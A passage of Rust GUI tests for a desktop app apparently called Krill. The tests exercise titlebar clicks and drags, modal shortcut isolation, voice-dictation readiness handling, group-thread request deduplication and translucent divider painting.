    cx.run_until_parked();

    // 5. Right panel top bar empty space triggers, while its tab/action buttons do NOT.
    let diff_top = cx.debug_bounds("diff-panel-top-bar").unwrap();
    let diff_last_tab = cx.debug_bounds("diff-tab-history").unwrap();
    let diff_refresh = cx.debug_bounds("diff-refresh").unwrap();
    if f32::from(diff_refresh.left() - diff_last_tab.right()) > 12.0 {
        let right_empty = gpui::point(
            (diff_last_tab.right() + diff_refresh.left()) / 2.,
            diff_top.center().y,
        );
        double_click(cx, right_empty);
        assert_eq!(
            count(cx),
            5,
            "right panel top bar empty space must trigger titlebar double-click"
        );
    }
    let before_right_btn = count(cx);
    double_click(cx, diff_last_tab.center());
    double_click(cx, diff_refresh.center());
    assert_eq!(
        count(cx),
        before_right_btn,
        "right panel tab/action buttons must not trigger titlebar double-click"
    );

    // 6. Dragging empty titlebar initiates native window move; dragging a tab does NOT.
    let tab0 = cx.debug_bounds("session-tab-0").unwrap();
    let moves_before = moves(cx);
    cx.simulate_mouse_down(tab0.center(), MouseButton::Left, gpui::Modifiers::none());
    cx.simulate_event(gpui::MouseMoveEvent {
        position: gpui::point(tab0.center().x + px(12.), tab0.center().y),
        pressed_button: Some(MouseButton::Left),
        modifiers: gpui::Modifiers::none(),
    });
    cx.simulate_mouse_up(
        gpui::point(tab0.center().x + px(12.), tab0.center().y),
        MouseButton::Left,
        gpui::Modifiers::none(),
    );
    cx.run_until_parked();
    assert_eq!(
        moves(cx),
        moves_before,
        "dragging a tab must not trigger native window move"
    );

    let drag_strip = cx.debug_bounds("titlebar-drag").unwrap();
    cx.simulate_mouse_down(
        drag_strip.center(),
        MouseButton::Left,
        gpui::Modifiers::none(),
    );
    cx.simulate_event(gpui::MouseMoveEvent {
        position: gpui::point(drag_strip.center().x + px(8.), drag_strip.center().y),
        pressed_button: Some(MouseButton::Left),
        modifiers: gpui::Modifiers::none(),
    });
    cx.simulate_mouse_up(
        gpui::point(drag_strip.center().x + px(8.), drag_strip.center().y),
        MouseButton::Left,
        gpui::Modifiers::none(),
    );
    cx.run_until_parked();
    assert_eq!(
        moves(cx),
        moves_before + 1,
        "dragging empty titlebar space must initiate native window move"
    );

    // Collapsed sidebar on project tab: traffic-light padding in titlebar left of toggle-sidebar still zooms.
    view.update(cx, super::Shell::toggle_sidebar);
    cx.run_until_parked();
    let collapsed_toggle = cx.debug_bounds("toggle-sidebar").unwrap();
    let before_collapsed = count(cx);
    double_click(
        cx,
        gpui::point(collapsed_toggle.left() / 2., collapsed_toggle.center().y),
    );
    assert_eq!(
        count(cx),
        before_collapsed + 1,
        "titlebar traffic-light padding when sidebar collapsed must trigger titlebar double-click"
    );

    // 7. Bot Home single chat hides the top tab bar (`titlebar`, `new-tab`, `session-tab-0`).
    let home_sid = SessionId(791);
    view.update(cx, |s, cx| {
        s.toggle_sidebar(cx);
        s.layout.activate(0);
        let pane = s.layout.active_tab().focused;
        s.layout.set_session(pane, home_sid);
        s.layout.set_chat_view(pane, true);
        s.sidebar_bots = vec![section_bot(
            "bot-titlebar",
            "TitlebarBot",
            vec![live_chat("bot-titlebar", 791, None)],
        )];
        cx.notify();
    });
    cx.run_until_parked();

    assert!(
        cx.debug_bounds("titlebar").is_none(),
        "bot Home single chat must hide the top tab bar"
    );
    assert!(cx.debug_bounds("session-tab-0").is_none());
    assert!(cx.debug_bounds("new-tab").is_none());
    assert!(cx.debug_bounds("chat-top-header").is_some());

    // 8. In-app Settings modal header must NOT trigger main-window titlebar double-click.
    view.update(cx, |s, cx| {
        s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
    });
    cx.run_until_parked();
    let modal_header = cx.debug_bounds("admin-page-header").unwrap();
    let modal_close = cx.debug_bounds("admin-modal-close").unwrap();
    let before_modal = count(cx);
    double_click(
        cx,
        gpui::point(modal_close.left() - px(24.), modal_header.center().y),
    );
    assert_eq!(
        count(cx),
        before_modal,
        "double-clicking in-app Settings modal header must not zoom the main window"
    );
}

#[gpui::test]
fn sidebar_scope_switch_filters_projects_and_tools(cx: &mut TestAppContext) {
    let (_view, cx) = open(cx, state_path("sidebar-scope-switch"));
    assert!(cx.debug_bounds("sidebar-scope-switch").is_some());
    assert!(cx.debug_bounds("nav-artifacts").is_some());
    assert!(cx.debug_bounds("bots-section-header").is_some());
    assert!(cx.debug_bounds("sidebar-header").is_some());

    let click_scope = |selector: &'static str, cx: &mut gpui::VisualTestContext| {
        let bounds = cx
            .debug_bounds(selector)
            .unwrap_or_else(|| panic!("missing {selector}"));
        cx.simulate_click(bounds.center(), gpui::Modifiers::default());
        cx.run_until_parked();
    };

    click_scope("sidebar-scope-projects", cx);
    assert!(cx.debug_bounds("sidebar-header").is_some());
    assert!(cx.debug_bounds("nav-artifacts").is_none());
    assert!(cx.debug_bounds("bots-section-header").is_none());

    click_scope("sidebar-scope-tools", cx);
    assert!(cx.debug_bounds("nav-artifacts").is_some());
    assert!(cx.debug_bounds("bots-section-header").is_some());
    assert!(cx.debug_bounds("sidebar-header").is_none());

    click_scope("sidebar-scope-all", cx);
    assert!(cx.debug_bounds("nav-artifacts").is_some());
    assert!(cx.debug_bounds("bots-section-header").is_some());
    assert!(cx.debug_bounds("sidebar-header").is_some());
}

#[gpui::test]
fn dashboard_blocks_background_tab_workspace_and_pane_shortcuts(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("modal-shortcut-isolation"));
    let (tab0, tab1, pane_before) = cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let tab0 = s.layout.active();
            s.change(true, cx, |l| {
                l.new_tab_after(0);
                l.split(Axis::Horizontal);
            });
            let tab1 = s.layout.active();
            let pane = s.layout.focused();
            (tab0, tab1, pane)
        })
    });
    assert_ne!(tab0, tab1);
    cx.run_until_parked();

    // Open Settings modal: background tab/workspace/pane shortcuts must not mutate Shell state.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("admin-center").is_some());
    cx.simulate_keystrokes("tab");
    cx.run_until_parked();
    cx.update(|window, cx| {
        assert!(window.focused(cx).is_some());
        assert_ne!(
            window.focused(cx),
            Some(view.read(cx).focus.clone()),
            "Tab inside admin-center must stay inside modal focus scope"
        );
    });
    // ⌘1~9 in Settings closes Settings and switches tabs (OWE-860); pane focus moves stay blocked.
    cx.dispatch_action(FocusPaneLeft);
    cx.run_until_parked();
    let after_modal = layout_of(&view, cx);
    assert_eq!(after_modal.active(), tab1);
    assert_eq!(after_modal.focused(), pane_before);

    // Close Settings and open Dashboard: shortcuts stay blocked behind Dashboard too.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.close_settings(None, cx);
            s.dashboard(cx);
        });
    });
    cx.run_until_parked();
    cx.dispatch_action(ActivateTab1);
    cx.dispatch_action(FocusPaneLeft);
    cx.run_until_parked();
    let after_dashboard = layout_of(&view, cx);
    assert_eq!(after_dashboard.active(), tab1);
    assert_eq!(after_dashboard.focused(), pane_before);

    // Closing Dashboard restores normal ActivateTab1 behavior.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.close_dashboard(None, cx));
    });
    cx.dispatch_action(ActivateTab1);
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).active(), tab0);
}

#[gpui::test]
fn voice_shortcut_sync_retries_after_error_and_insert_does_not_steal_modal_focus(
    cx: &mut TestAppContext,
) {
    use std::sync::atomic::{AtomicBool, Ordering};
    let (view, cx) = open(cx, state_path("voice-retry-focus"));
    let should_fail = Arc::new(AtomicBool::new(true));
    let fail_flag = Arc::clone(&should_fail);
    let voice_call: krill_app_core::voice::VoiceCall = Arc::new(move |req| match req {
        krill_proto::voice::VoiceRequest::Status => {
            if fail_flag.load(Ordering::SeqCst) {
                Err(std::io::Error::new(
                    std::io::ErrorKind::NotConnected,
                    "offline",
                ))
            } else {
                Ok(krill_proto::voice::VoiceReply::Status(
                    krill_proto::voice::VoiceStatusInfo {
                        available: true,
                        status: krill_proto::voice::VoiceConnectionStatus::Ready,
                        app_version: Some("1.5.0".into()),
                        engine_ready: true,
                        engine_error: None,
                        refine_available: true,
                        refine_enabled: true,
                        vocab_count: 0,
                    },
                ))
            }
        }
        krill_proto::voice::VoiceRequest::ConfigGet => {
            if fail_flag.load(Ordering::SeqCst) {
                Err(std::io::Error::new(
                    std::io::ErrorKind::NotConnected,
                    "offline",
                ))
            } else {
                Ok(krill_proto::voice::VoiceReply::Config(
                    krill_proto::voice::VoiceConfig {
                        refine_enabled: true,
                        desktop_shortcut: "Ctrl+Shift+V".into(),
                        pinned_vocab: Vec::new(),
                        ignored_vocab: Vec::new(),
                        auto_vocab: Vec::new(),
                    },
                ))
            }
        }
        _ => Err(std::io::Error::other("unused")),
    });

    let pane = layout_of(&view, cx).active_tab().focused;
    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.voice.call = Some(voice_call);
            s.attach_test(pane, SessionId(91), ours, cx);
            s.layout.set_session(pane, SessionId(91));
            s.layout.set_chat_view(pane, true);
            s.ensure_voice_status_synced(cx);
        });
    });
    cx.run_until_parked();

    cx.update(|_, cx| {
        let s = view.read(cx);
        assert!(
            !s.voice.shortcut_loaded && !s.voice.status_loading,
            "failed ConfigGet must not latch shortcut_loaded"
        );
        assert!(!s.voice.pipito_ready);
        assert_eq!(
            s.voice.shortcut,
            krill_proto::voice::DEFAULT_DESKTOP_SHORTCUT
        );
    });

    should_fail.store(false, Ordering::SeqCst);
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.refresh_voice_status_now(cx);
            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
            let _ = window;
        });
    });
    cx.run_until_parked();

    let key = chat::local_key(SessionId(91));
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            assert!(s.voice.shortcut_loaded);
            assert_eq!(s.voice.shortcut, "Ctrl+Shift+V");
            s.insert_voice_text(
                &voice::VoiceComposerTarget::Chat(key.clone()),
                "dictated phrase",
                window,
                cx,
            );
        });
    });
    cx.run_until_parked();

    cx.update(|window, cx| {
        let s = view.read(cx);
        let input = &s.chat.inputs[&key].0;
        assert_eq!(input.read(cx).value().as_str(), "dictated phrase");
        assert!(
            !input.read(cx).focus_handle(cx).is_focused(window),
            "voice insertion must not steal focus away from an open blocking modal"
        );
    });
}

#[gpui::test]
fn new_group_thread_deduplicates_in_flight_and_fences_tab_switch_on_navigation(
    cx: &mut TestAppContext,
) {
    use std::sync::atomic::{AtomicUsize, Ordering};
    let (view, cx) = open(cx, state_path("group-thread-fence"));
    let (entered_tx, entered_rx) = tokio::sync::oneshot::channel();
    let (release_tx, release_rx) = tokio::sync::oneshot::channel();
    let calls = Arc::new(AtomicUsize::new(0));
    let gate = std::sync::Mutex::new(Some((entered_tx, release_rx, cx.executor())));
    let rpc_calls = Arc::clone(&calls);

    let rpc: krill_bots_ui::bots::BotRpcCall = Arc::new(move |req| match req {
        krill_proto::bots::BotRpcRequest::NewGroupThread { group_id, .. } => {
            rpc_calls.fetch_add(1, Ordering::SeqCst);
            if let Some((entered, release, executor)) = gate.lock().unwrap().take() {
                entered.send(()).unwrap();
                let wait = async {
                    release.await.unwrap();
                };
                let mut wait = std::pin::pin!(wait);
                executor
                    .scheduler_executor()
                    .scheduler()
                    .block(None, wait.as_mut(), None);
            }
            Ok(krill_proto::bots::BotRpcResponse::GroupView(
                krill_proto::bots::BotGroupView {
                    group: krill_proto::bots::BotGroupChat {
                        id: group_id.clone(),
                        name: "Group".into(),
                        bot_ids: Vec::new(),
                        description: String::new(),
                        created_at_ms: 1,
                        updated_at_ms: 1,
                    },
                    threads: vec![krill_proto::bots::BotGroupThread {
                        thread_id: "thr-new".into(),
                        group_id: group_id.clone(),
                        title: String::new(),
                        created_at_ms: 2,
                        updated_at_ms: 2,
                    }],
                    messages: Vec::new(),
                    active_run: false,
                },
            ))
        }
        _ => Ok(krill_proto::bots::BotRpcResponse::Ok),
    });

    let initial_tab = layout_of(&view, cx).active();
    let mut nav_cx = cx.clone();
    let nav_view = view.clone();
    let nav_task = cx.spawn(async move |_| {
        entered_rx.await.unwrap();
        nav_cx.update(|_, cx| {
            nav_view.update(cx, |s, cx| {
                s.change(true, cx, |l| l.new_tab_after(0));
            });
        });
        release_tx.send(()).unwrap();
    });

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(rpc);
            s.create_and_open_group_thread_on(
                &krill_app_core::hosts::HostId::Local,
                "grp-1".into(),
                window,
                cx,
            );
            s.create_and_open_group_thread_on(
                &krill_app_core::hosts::HostId::Local,
                "grp-1".into(),
                window,
                cx,
            );
            assert!(s.bot_ui.group_chat.create_thread_task.is_some());
        });
    });
    cx.run_until_parked();
    drop(nav_task);

    assert_eq!(calls.load(Ordering::SeqCst), 1);
    let after = layout_of(&view, cx);
    assert_ne!(after.active(), initial_tab);
    assert!(
        after.focused().and_then(|p| after.group_pane(p)).is_none(),
        "stale NewGroupThread completion must not hijack tab after user navigated away"
    );
}

#[test]
fn column_divider_bg_uses_smoked_glass_chrome_when_translucent() {
    use krill_app_core::ui::{DARK, LIGHT, MIDNIGHT, is_dark_palette, smoked_glass_chrome};

    for palette in [&MIDNIGHT, &DARK, &LIGHT] {
        let is_dark = is_dark_palette(palette);
        let translucent_bg = column_divider_bg(palette, true);
        assert_eq!(
            translucent_bg,
            smoked_glass_chrome(palette.sidebar, true, is_dark)
        );
        assert!(
            translucent_bg.a > 0.0,
            "translucent column divider must paint smoked glass chrome, not a transparent hole"
        );

        let opaque_bg = column_divider_bg(palette, false);
        assert_eq!(opaque_bg, palette.sidebar);
    }
}

#[gpui::test]
fn column_divider_element_paints_background_in_translucent_mode(cx: &mut TestAppContext) {
    let (view, visual) = open(cx, state_path("divider-glass-background"));
    let expected = visual.update(|_, cx| {
        let palette = krill_app_core::ui::palette(cx);
        let bg = column_divider_bg(palette, true);
        view.update(cx, |_, cx| {
            for (id, drag) in [
                ("divider-sidebar", Drag::Sidebar),
                ("divider-panel", Drag::Panel),
            ] {
                let mut el = divider(id.into(), drag, Axis::Horizontal, bg, cx);
                assert_eq!(
                    el.style().background,
                    Some(gpui::Fill::Color(bg.into())),
                    "{id} must paint its smoked glass background across the full grab area"
                );
            }
        });
        bg
    });
    assert!(expected.a > 0.0);
}

#[gpui::test]
fn pipito_guard_hides_mic_skips_shortcut_recovers_dynamically_and_handles_runtime_race(
    cx: &mut TestAppContext,
) {
    use super::bot_group_chat::{GroupRoomKey, RoomState};
    use super::voice::{VoiceComposerTarget, VoicePhase};
    use krill_app_core::hosts::HostId;
    use krill_app_core::platform::audio::AudioLevelHandle;
    use krill_proto::bots::{BotGroupChat, BotGroupReplyAudience, BotGroupSummary};
    use krill_proto::voice::{
        VoiceConfig, VoiceConnectionStatus, VoiceReply, VoiceRequest, VoiceStatusInfo,
    };
    use std::sync::atomic::{AtomicBool, AtomicU8, Ordering};
    use std::time::Instant;

    let (view, cx) = open(cx, state_path("pipito-guard-desktop"));
    cx.update(|window, _| window.activate_window());
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let sid = SessionId(8891);
    let chat_key = (HostId::Local, sid);
    let pane = layout_of(&view, cx).active_tab().focused;

    // 0 = NotRunning, 1 = Loading, 2 = Ready, 3 = NotInstalled
    let status_mode = Arc::new(AtomicU8::new(0));
    let mode_c = Arc::clone(&status_mode);
    let voice_call: krill_app_core::voice::VoiceCall = Arc::new(move |req| match req {
        VoiceRequest::Status => {
            let status = match mode_c.load(Ordering::Acquire) {
                1 => VoiceConnectionStatus::Loading,
                2 => VoiceConnectionStatus::Ready,
                3 => VoiceConnectionStatus::NotInstalled,
                _ => VoiceConnectionStatus::NotRunning,
            };
            let ready = status == VoiceConnectionStatus::Ready;
            Ok(VoiceReply::Status(VoiceStatusInfo {
                available: ready,
                status,
                app_version: ready.then(|| "1.5.0".into()),
                engine_ready: ready,
                engine_error: None,
                refine_available: ready,
                refine_enabled: true,
                vocab_count: 0,
            }))
        }
        VoiceRequest::ConfigGet => Ok(VoiceReply::Config(VoiceConfig {
            desktop_shortcut: "Alt+Shift+Space".into(),
            ..VoiceConfig::default()
        })),
        _ => Err(std::io::Error::new(
            std::io::ErrorKind::NotConnected,
            "Pipito is not running",
        )),
    });

    // 1. Default & NotRunning -> chat composer renders NO mic button, shortcut is NOT consumed, ZERO toast.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.sidebar_collapsed = true;
            s.panel_collapsed = true;
            s.voice.call = Some(voice_call);
            assert!(!s.voice.pipito_ready, "pipito_ready must default to false");
            s.attach_test(pane, sid, ours, cx);
            s.layout.set_session(pane, sid);
            s.layout.set_chat_view(pane, true);
            let input = s.ensure_chat_input(chat_key.clone(), window, cx);
            input.update(cx, |state, cx| state.focus(window, cx));
            cx.notify();
        });
    });
    cx.run_until_parked();

    assert!(
        cx.debug_bounds("composer-voice-mic").is_none(),
        "chat composer must NOT render composer-voice-mic when Pipito is NotRunning"
    );

    let key_ev = |held: bool| gpui::KeyDownEvent {
        keystroke: gpui::Keystroke::parse("alt-shift-space").unwrap(),
        is_held: held,
        prefer_character_input: false,
    };
    let (handled_fresh, handled_held) = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let fresh = s.handle_voice_shortcut(&key_ev(false), window, cx);
            let held = s.handle_voice_shortcut(&key_ev(true), window, cx);
            (fresh, held)
        })
    });
    assert!(
        !handled_fresh && !handled_held,
        "voice shortcut must NOT consume keystrokes (fresh or held) when Pipito is not ready"
    );
    view.read_with(cx, |s, _| {
        assert!(matches!(s.voice.phase, VoicePhase::Idle));
        assert!(
            s.notice.is_none(),
            "shortcut while Pipito is stopped must never pop up a toast: {:?}",
            s.notice
        );
    });

    // Loading and NotInstalled also keep mic hidden and shortcut disabled.
    for mode in [1_u8, 3_u8] {
        status_mode.store(mode, Ordering::Release);
        view.update(cx, super::Shell::refresh_voice_status_now);
        cx.run_until_parked();
        view.read_with(cx, |s, _| assert!(!s.voice.pipito_ready));
        assert!(cx.debug_bounds("composer-voice-mic").is_none());
    }

    // 2. Pipito launches -> transitions to Ready dynamically without restart -> mic appears!
    status_mode.store(2, Ordering::Release);
    view.update(cx, super::Shell::refresh_voice_status_if_idle);
    cx.run_until_parked();
    view.read_with(cx, |s, _| assert!(s.voice.pipito_ready));
    assert!(
        cx.debug_bounds("composer-voice-mic").is_some(),
        "chat composer must automatically show composer-voice-mic once Pipito becomes Ready"
    );

    // 3. Pipito quits -> transitions back to NotRunning -> mic hides & shortcut stops intercepting.
    status_mode.store(0, Ordering::Release);
    view.update(cx, super::Shell::refresh_voice_status_if_idle);
    cx.run_until_parked();
    view.read_with(cx, |s, _| assert!(!s.voice.pipito_ready));
    assert!(
        cx.debug_bounds("composer-voice-mic").is_none(),
        "chat composer must automatically hide composer-voice-mic once Pipito quits"
    );
    let handled_after_quit = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.handle_voice_shortcut(&key_ev(false), window, cx)
        })
    });
    assert!(!handled_after_quit);

    // 4. Active dictation keeps mic rendered so user can always stop in-flight recording.
    view.update(cx, |s, cx| {
        s.voice.phase = VoicePhase::Starting {
            session_id: 10,
            target: VoiceComposerTarget::Chat(chat_key.clone()),
            started_at: Instant::now(),
            level: AudioLevelHandle::new(),
            aborted: Arc::new(AtomicBool::new(false)),
        };
        cx.notify();
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("composer-voice-mic").is_some(),
        "in-flight recording must keep mic button rendered until stopped"
    );

    // 5. Runtime race fallback: "Pipito is not running" / "Pipito is not installed" during
    //    transcription immediately flips pipito_ready=false and hides mic button.
    for race_err in ["Pipito is not running", "Pipito is not installed"] {
        cx.update(|window, cx| {
            view.update(cx, |s, cx| {
                s.voice.pipito_ready = true;
                s.voice.phase = VoicePhase::Transcribing {
                    session_id: 11,
                    target: VoiceComposerTarget::Chat(chat_key.clone()),
                };
                s.finish_voice_transcription(11, Err(race_err.to_owned()), window, cx);
            });
        });
        cx.run_until_parked();
        view.read_with(cx, |s, _| {
            assert!(
                !s.voice.pipito_ready,
                "runtime error {race_err:?} must immediately flip pipito_ready=false"
            );
        });
        assert!(
            cx.debug_bounds("composer-voice-mic").is_none(),
            "mic button must disappear immediately after runtime error {race_err:?}"
        );
    }

    // 6. Group chat composer also hides mic when Pipito is not ready and shows it when Ready.
    let group_key = GroupRoomKey {
        host: HostId::Local,
        group_id: "grp-pipito-guard".into(),
        thread_id: None,
    };
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.voice.flash_task = None;
            s.voice.phase = VoicePhase::Idle;
            let grp = BotGroupChat {
                id: "grp-pipito-guard".into(),
                name: "Guard Crew".into(),
                bot_ids: Vec::new(),
                description: String::new(),
                created_at_ms: 1,
                updated_at_ms: 1,
            };
            s.sidebar_groups = vec![crate::shell::bot_section::SidebarGroup {
                host: HostId::Local,
                summary: BotGroupSummary {
                    group: grp,
                    reply_audience: BotGroupReplyAudience::All,
                    threads: Vec::new(),
                    latest_message: None,
                    active_turns: Vec::new(),
                },
            }];
            s.layout.new_tab();
            let gp = s.layout.focused().unwrap();
            s.layout.set_group_pane(
                gp,
                Some(krill_app_core::layout::GroupPaneTarget {
                    group_id: "grp-pipito-guard".into(),
                    thread_id: None,
                }),
            );
            s.bot_ui
                .group_chat
                .rooms
                .insert(group_key.clone(), RoomState::default());
            let _ = s.ensure_group_composer(&group_key, window, cx);
            cx.notify();
        });
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("composer-voice-mic").is_none(),
        "group chat composer must NOT render composer-voice-mic when Pipito is not ready"
    );

    status_mode.store(2, Ordering::Release);
    view.update(cx, super::Shell::refresh_voice_status_now);
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("composer-voice-mic").is_some(),
        "group chat composer must show composer-voice-mic once Pipito becomes Ready"
    );
}
